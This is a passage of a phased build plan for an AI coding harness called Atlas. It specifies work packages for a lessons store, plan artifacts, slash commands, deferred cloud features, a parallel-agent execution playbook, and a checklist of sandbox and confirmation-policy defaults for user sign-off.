#### WP-4B — Persistent `code-lessons` Learning Store & Reviewable `/plan` Artifacts + UI Endpoint
- **Priority:** P1 | **Wave:** 4a | **Depends On:** Wave 3 | **Parallelizable With:** `WP-4A`, `WP-4C`
- **ADR IDs:** `B9`, `D3` (artifacts + feedback gate)
- **File Ownership:**
  - **Create:** `src/atlas/lessons.py`, `src/atlas/artifacts.py`, `tests/test_lessons_and_artifacts.py`
  - **Modify:** `src/atlas/ui/server.py` (add read-only plural `GET /api/artifacts` and `/api/artifacts/<name>` behind existing `net_guard` + safe-path validation while preserving existing singular `GET /api/artifact/<name>` at line 290), `src/atlas/repo_map.py` (read `.atlas/lessons.json` alongside read-only `.ua/code-lessons.json` in `lookup_repo_map`)
  - **Do Not Touch:** `src/atlas/tui/*`, `src/atlas/ui/static/index.html`, `src/atlas/engine/*`
- **Public Interfaces / Schemas:**
  ```python
  # lessons.py (.ua/code-lessons.json compatible)
  class LessonSection(StrictModel):
      title: str; line_range: tuple[int, int] | None = None; explanation: str
  class FileLessons(StrictModel):
      content_hash: str; overview: str; sections: list[LessonSection]
  class LessonStore:
      def load_fresh(self, workspace_root: Path, rel_path: str) -> FileLessons | None: ...  # auto-invalidates on SHA-256 mismatch
      def upsert(self, workspace_root: Path, rel_path: str, section: LessonSection, *, overview: str = "") -> None: ...

  # artifacts.py
  class ArtifactMetadata(StrictModel):
      name: str; summary: str; user_facing: bool = True; request_feedback: bool = False; sha256: str
  class ArtifactStore:
      def write_artifact(self, name: str, content: str, *, summary: str, user_facing: bool = True, request_feedback: bool = False) -> ArtifactMetadata: ...
      def list_artifacts(self) -> list[ArtifactMetadata]: ...
  ```
- **Implementation Steps:**
  1. Implement `LessonStore` reading `.ua/code-lessons.json` (read-only) and persisting Atlas lessons to `.atlas/lessons.json` with SHA-256 `content_hash` auto-invalidation whenever a file changes on disk, and wire `lookup_repo_map()` in `src/atlas/repo_map.py` to query fresh `.atlas/lessons.json` entries alongside `.ua/code-lessons.json`.
  2. Implement `ArtifactStore` writing structured Markdown artifacts (`plan.md`, `design.md`, `review.md`) to `.atlas/artifacts/` or `runs/<id>/artifacts/` with SHA-256 hashes (compatible with `runner.record_approval` and `SUPERPOWERS_ALIGNMENT_PLAN.md` §3.2).
  3. Expose read-only plural `GET /api/artifacts` and `/api/artifacts/<name>` in `src/atlas/ui/server.py` with path-traversal protection and existing `D1` `net_guard` enforcement, preserving existing singular `GET /api/artifact/<name>` (`ui/server.py:290`, tested in `tests/test_ui_server.py:95,104`).
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_lessons_and_artifacts.py tests/test_ui_server.py` + full suite green.
  - Editing a tracked file automatically invalidates its stale lesson in `LessonStore.load_fresh()`.

#### WP-4C — Extended Slash Command Parser & Autocompleters
- **Priority:** P1 | **Wave:** 4a | **Depends On:** Wave 3 | **Parallelizable With:** `WP-4A`, `WP-4B`
- **ADR IDs:** `D4` (parser + completers)
- **File Ownership:**
  - **Create:** `tests/test_slash_commands_extended.py`
  - **Modify:** `src/atlas/tui/slash.py`, `src/atlas/tui/completers.py`
  - **Do Not Touch:** `src/atlas/tui/app.py`, `src/atlas/tui/renderer.py`, `src/atlas/ui/*`, `src/atlas/engine/*`
- **Implementation Steps:**
  1. Extend `parse_user_input` in `src/atlas/tui/slash.py` to recognize `/plan`, `/context`, `/rewind` (alias `/undo`), `/fork`, `/grill-me`, `/goal`, `/learn`, `/btw`, `/diff`, and `/artifact` while preserving 100% of existing `INTERACTIVE_CLI_PLAN.md` commands and natural-language build intent classification.
  2. Update `src/atlas/tui/completers.py` with help strings and argument completions for all new commands.
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_slash_commands_extended.py` + existing `tui` slash tests green.

#### WP-4D — TUI Interactive Session Wiring (`/plan`, `/context`, `/rewind`, `/fork`, `/grill-me`, `/goal`, `/learn`, `/btw`, `/diff` & `escape_filter`)
- **Priority:** P1 | **Wave:** 4b | **Depends On:** `WP-4A`, `WP-4B`, `WP-4C` | **Parallelizable With:** None (atomic Wave 4 integration PR)
- **ADR IDs:** `A11` (wiring), `B9` (wiring), `C7` (TUI wiring), `D3` (wiring), `D4` (wiring)
- **File Ownership:**
  - **Create:** `tests/test_tui_ergonomics_integration.py`
  - **Modify:** `src/atlas/tui/app.py` (`handle_slash` lines 582–917), `src/atlas/engine/tools.py` (pipe `run_command` output through `strip_pty_queries` + register `TaskTrackerTool`/`ThinkTool`/`UpdateStepsTool`/`UpdateFocusTool` while asserting local tool count `< 15`)
  - **Do Not Touch:** `src/atlas/ui/server.py`, `src/atlas/runner.py`, `src/atlas/harnesses/{antigravity,claude_code,acp}.py`
- **Implementation Steps:**
  1. Wire all 10 new slash commands in `AtlasInteractiveSession.handle_slash`:
     - `/plan [topic]`: switches to read-only exploration, emits reviewable plan artifact (`ArtifactStore`), prompts user `Proceed / Revise / Cancel`.
     - `/context`: displays live token breakdown (system, rules, repo-map, history, tool outputs) against Gemma's 49,152-token window.
     - `/rewind [n|event_id]` & `/fork [name]`: delegates to `TrajectoryLog.navigate_to()` / `fork()` (plus optional git/file undo notice).
     - `/grill-me [topic]`: single-question-at-a-time interactive design interview with recommended option feeding `spec_writer.py`.
     - `/goal <objective>`: runs `GoalController` verify-until-green loop in chat (respecting `Esc`/`Ctrl+C` cancellation).
     - `/learn [note]`: proposes a durable file-linked lesson or rule, writing to `.atlas/lessons.json` (`LessonStore`) only after explicit user confirmation.
     - `/btw <question>`: executes an ephemeral side query against current context without appending to `TrajectoryLog` or mutating the main MLX KV-cache prefix.
     - `/diff` & `/artifact [name]`: displays workspace git/snapshot diff or renders saved reviewable artifacts.
  2. Apply `strip_pty_queries` in `engine/tools.py` for shell outputs and register `TaskTrackerTool`/`ThinkTool`/`UpdateStepsTool`/`UpdateFocusTool` conditionally (keeping total active local tools strictly `< 15`).
- **Verification & Acceptance Criteria:**
  - `.venv/bin/pytest -q tests/test_tui_ergonomics_integration.py tests/test_tui_*.py` + full suite + `mypy`/`ruff` green.
  - `/btw` leaves main `TrajectoryLog.leaf_event_id` and `messages` length completely unchanged.

---

### Wave 5 — Deferred P2 Extensibility (Post-Review, Opt-In, Strictly Cloud/Future)

Wave 5 items are **explicitly deferred** until Waves 0–4 are verified in live use on M5 Pro. Each WP is standalone and opt-in:

#### WP-5A — Cloud-Only Dynamic Python Workflows (`run_workflow`), Cloud Swarm & `/schedule`
- **Priority:** P2 | **Wave:** 5 | **Depends On:** Wave 3 | **Parallelizable With:** `WP-5B`, `WP-5C`
- **ADR IDs:** `C9` (workflows, cloud swarm, `/schedule`)
- **File Ownership:** Create `src/atlas/workflows.py`, `src/atlas/swarm.py`, `tests/test_workflows_cloud.py` (modify `src/atlas/cli.py` only when `/schedule` CLI entry is enabled).
- **Scope:** Plain async Python primitives (`agent()`, `parallel()`, `pipeline()`, `phase()`, `call_tool()`) strictly enforcing cloud-only backends (refusing local Gemma fan-out on 24 GB RAM), optional cloud-only message-board swarm (`workspace="share"|"branch"`), and one-shot/cron `/schedule` automation.

#### WP-5B — MCP Client (Stdio + Streamable HTTP) & Optional Bidirectional `atlas acp` Server
- **Priority:** P2 | **Wave:** 5 | **Depends On:** Wave 3 (`WP-3A`) | **Parallelizable With:** `WP-5A`, `WP-5C`
- **ADR IDs:** `C9` (MCP client), `C1` (`atlas acp` server)
- **File Ownership:** Create `src/atlas/mcp.py`, `src/atlas/harnesses/acp_server.py`, `tests/test_mcp_client.py`.
- **Scope:** `mcp_config.json` client supporting **Stdio and Streamable HTTP only** (no legacy HTTP+SSE), gated behind role allowlists / deferred discovery so local 12B Gemma stays `< 15` tools; optional `atlas acp` server letting Zed/JetBrains/`agy` host Atlas.

#### WP-5C — Optional Cloud `gemini-decision-1` Gate, `LLMSecurityAnalyzer`, Persistent Shell/Tmux, Non-Native FC, Skill Evals & Voice/Live `NON_BLOCKING` Substrate
- **Priority:** P2 | **Wave:** 5 | **Depends On:** Wave 4 | **Parallelizable With:** `WP-5A`, `WP-5B`
- **ADR IDs:** `A8` (`NonNativeToolCallingMixin`), `A11` (persistent shell/tmux), `B3` (`LLMSecurityAnalyzer`), `C4` (skill trigger evals), `C7` (`gemini-decision-1`), `D2` (voice / Gemini Live `NON_BLOCKING` substrate)
- **File Ownership:** Create `src/atlas/engine/terminal_session.py`, `src/atlas/engine/live_substrate.py`, `src/atlas/pipeline/decision_gate.py`, `tests/evals/test_skill_triggers.py`.
- **Scope:** Opt-in cloud `gemini-decision-1` calibrated rubric scorer (`v1beta`), opt-in cloud `LLMSecurityAnalyzer` plugged into `EnsembleSecurityAnalyzer`, optional persistent shell/tmux session behind `ToolExecutor`, `NonNativeToolCallingMixin` for models lacking OpenAI `tools`, skill trigger evals, and `interaction_status` (`IN_PROGRESS|IDLE`) + `NON_BLOCKING` async tool substrate for future Gemma 3 / `gemini-3.8-live` voice integration.

---

## 5. Multi-Agent / Swarm Execution Playbook

This build plan is structured so a coordinator (or human developer) can run each wave with parallel coding agents and **zero merge conflicts**:

### 5.1 Execution Order & Parallel Fan-Out Map
```text
Wave 0a (3 parallel):  WP-0A  ||  WP-0B  ||  WP-0C
                          └─────────┬──────────┘
Wave 0b + 1a (4 parallel): WP-0D  ||  WP-1A  ||  WP-1B  ||  WP-1C
                                        └──────────┬──────────┘
Wave 1b (1 integrator):                          WP-1D
                                                   │
Wave 2a (4 parallel):        WP-2A  ||  WP-2B  ||  WP-2C  ||  WP-2D
                               └───────────────────┴───────────┘
Wave 2b (1 integrator):                          WP-2E
                                                   │
Wave 3 (4 parallel):         WP-3A  ||  WP-3B  ||  WP-3C  ||  WP-3D
                               └───────────────────┴───────────┘
Wave 4a (3 parallel):             WP-4A  ||  WP-4B  ||  WP-4C
                                    └──────────┬──────────┘
Wave 4b (1 integrator):                      WP-4D
                                               │
Wave 5 (deferred P2, opt-in):     WP-5A  ||  WP-5B  ||  WP-5C
```

### 5.2 Per-Wave Swarm Rules
1. **Worktree / Shared-Copy Isolation:** Spawn parallel workers inside a sub-wave with `workspace="share"` (or dedicated git worktrees) and hand each worker ONLY its Work Package block from Section 4 — explicitly including its **Create / Modify / Do Not Touch** file list.
2. **Independent Verifier Gate:** After merging a sub-wave's disjoint branches onto the integration branch (in any order — files are strictly disjoint!), run one independent verification pass before starting the next wave:
   ```bash
   .venv/bin/ruff check .
   .venv/bin/mypy src/ --ignore-missing-imports
   .venv/bin/pytest -q
   .venv/bin/atlas validate-config
   .venv/bin/atlas validate-config --config config/harness.yaml
   ```
3. **Wave-Boundary Checkpoints (Human Review / Canary):**
   - **After Wave 0:** Verify `atlas doctor --config config/harness.yaml` shows masked auth sources and zero regressions.
   - **After Wave 1 (`WP-1D`):** Run one local Gemma 4 12B TUI smoke turn (`atlas chat`) and verify `cache_hit_ratio` rises across Turn 1 → Turn 3 and `StuckDetector` works cleanly.
   - **After Wave 2 (`WP-2E`):** Verify macOS `/usr/bin/sandbox-exec` smoke test on a generated Python app (`pytest` inside `app_dir`), `runs/<id>/events.jsonl` + `local_turns.jsonl` generation, and Turn-0 `RepoMapDigest <= 2,500` tokens.
   - **After Wave 3:** Run `atlas doctor --conformance` and live `ATLAS_ACP_CONTRACT=1` smoke check against `agy acp` / `claude-agent-acp`.
   - **After Wave 4:** Exercise `/plan`, `/context`, `/rewind`, `/fork`, `/goal`, `/learn`, `/btw`, and `/diff` in `atlas chat` + `atlas ui`.
4. **Session Memory Hygiene:** Before closing any wave that changes repo code, record outcomes via `brain log --agent <agent> ...` per vault rules (never touching `~/Documents/brain/personal/` or `human/`).

---

## 6. User Review & Sign-Off Checklist

Please confirm or tweak these **6 concise decisions** before Wave 0 kicks off (recommended defaults are listed first):

1. **Default Local Seatbelt Network Policy (`B3` / `WP-2C`):**
   - **Recommended:** `(deny network*)` by default when `sandbox=True` (aligns with offline build/test rules), with an opt-in config flag `sandbox_allow_localhost: false` for services that bind/probe `127.0.0.1` during local E2E verification.
2. **Default TUI `ConfirmationPolicy` Preset (`B8` / `WP-2C`):**
   - **Recommended:** Keep `ask` (`request-review` equivalent: ask before every write/shell command) as the default in `config/harness.yaml`, while adding `default` (auto-approve safe edits inside sandbox, ask outside) and `auto` (auto-approve low/medium risk, always ask `HIGH`, never override `hard_deny`) as opt-in `/permissions` presets.
3. **`TwoPhaseOrchestrator` (`C5` / `WP-3B`) vs. Superpowers `tasks` Mode:**
   - **Recommended:** Keep `builder.mode: whole` as the default initially, ship `builder.mode: orchestrator` (Cloud Planner → Local Gemma Executor with repair handback) as opt-in alongside Superpowers' `tasks` mode, and compare both via `atlas eval` before promoting a new default.
4. **Default Backend for Stateless `ask_oracle` (`C6` / `WP-3C`):**
   - **Recommended:** Route `ask_oracle` to the first configured subscription supervisor (`sonnet` via `ClaudeCodeAdapter`, falling back to `neon-medium` via `agy`), strictly honoring `chat.openrouter_fallback: ask|never` so it never incurs surprise OpenRouter billing.
5. **Primary Live ACP Targets (`C1` / `WP-3A`):**
   - **Recommended:** Ship offline mock-server tests first, then enable **`agy acp`** (natively installed) and **`claude-agent-acp`** (via `npx -y @zed-industries/claude-agent-acp` using `~/.claude`) as the first two live presets, keeping `opencode acp` and `codex-acp` config-ready.
6. **Execution Scope & Wave 5 Deferral:**
   - **Recommended:** Approve **Waves 0–4** (`P0` + `P1`, covering `A1–A11`, `B1–B9`, `C1–C8`, `D1`, `D3–D4`) for phased implementation now, and keep **Wave 5** (`P2`: `run_workflow`, MCP client, `gemini-decision-1`, persistent tmux shell, cloud swarm/`/schedule`, voice `NON_BLOCKING` substrate) explicitly deferred until Waves 0–4 are verified in daily use.
